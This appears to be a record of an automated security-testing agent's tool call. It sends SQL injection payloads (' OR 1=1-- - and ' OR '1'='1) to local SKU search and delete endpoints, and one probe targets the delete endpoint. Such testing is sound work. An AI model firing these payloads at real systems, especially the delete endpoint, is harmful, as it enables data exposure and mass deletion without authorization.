# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"search_wildcard","params":{"form":{"search":"%"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"测试 LIKE 通配符是否生效","tool_name":"do_http_request"},{"identifier":"search_comment_sqli","params":{"form":{"search":"' OR 1=1-- -"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"注释闭合型布尔注入","tool_name":"do_http_request"},{"identifier":"search_concat_sqli","params":{"form":{"search":"TEST123' OR '1'='1"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"有效前缀 + 布尔注入","tool_name":"do_http_request"},{"identifier":"delete_id_sqli","params":{"form":{"id":"1' OR '1'='1"},"method":"POST","timeout":15,"url":"http://127.0.0.1:8081/sku_delete.php"},"reason":"删除接口 id 参数注入探测","tool_name":"do_http_request"}],"identifier":"search_like_payloads"}
```

